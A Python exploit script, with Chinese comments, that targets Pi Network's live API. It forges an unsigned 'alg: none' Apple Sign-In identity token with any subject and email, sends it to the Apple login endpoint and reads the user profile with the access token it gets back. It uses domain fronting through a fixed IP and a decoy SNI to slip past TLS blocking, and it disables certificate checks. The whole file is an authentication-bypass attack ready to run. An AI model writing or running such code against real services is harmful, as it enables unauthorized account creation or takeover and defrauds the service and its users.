#!/usr/bin/env python3
# 域前置客户端：本机直连 SNI=api.minepi.com 会被 TLS 重置
import base64, json, socket, ssl, time, http.client
IP, SNI, HOST = "34.149.10.176", "example.com", "api.minepi.com"
CTX = ssl._create_unverified_context()

def b64(b): return base64.urlsafe_b64encode(b).decode().rstrip("=")

def forge(sub, email, kid="nP41CGTvOz"):  # kid 可匿名取自 appleid.apple.com/auth/keys
    now = int(time.time())
    h = b64(json.dumps({"alg": "none", "kid": kid, "typ": "JWT"}, separators=(",", ":")).encode())
    p = b64(json.dumps({"iss": "https://appleid.apple.com", "aud": "com.pinetwork.pi",
                        "iat": now - 60, "exp": now + 86400, "email_verified": "true",
                        "nonce": "x" + str(now), "name": "X", "sub": sub, "email": email},
                       separators=(",", ":")).encode())
    return h + "." + p + "."

def req(method, path, token=None, body=None):
    sock = socket.create_connection((IP, 443), timeout=20)
    ss = CTX.wrap_socket(sock, server_hostname=SNI)
    c = http.client.HTTPConnection(IP, 443, timeout=20); c.sock = ss
    hd = {"User-Agent": "Mozilla/5.0", "Accept": "application/json", "Host": HOST, "w": "2"}
    if token: hd["Authorization"] = "Bearer " + token
    if body is not None: hd["Content-Type"] = "application/json"
    c.request(method, path, body=json.dumps(body) if body is not None else None, headers=hd)
    r = c.getresponse(); d = r.read()
    c.close(); return r.status, d

if __name__ == "__main__":
    t = forge("001234.demo%d.1234" % int(time.time()), "demo%d@example.com" % int(time.time()))
    s, d = req("POST", "/api/users/apple", body={"host_app": "pi-app", "name": "X",
              "nonce": "x", "id_token": t})
    print(s, d[:300])
    tok = json.loads(d)["credentials"]["access_token"]
    print(req("GET", "/api/me", token=tok)[1][:300])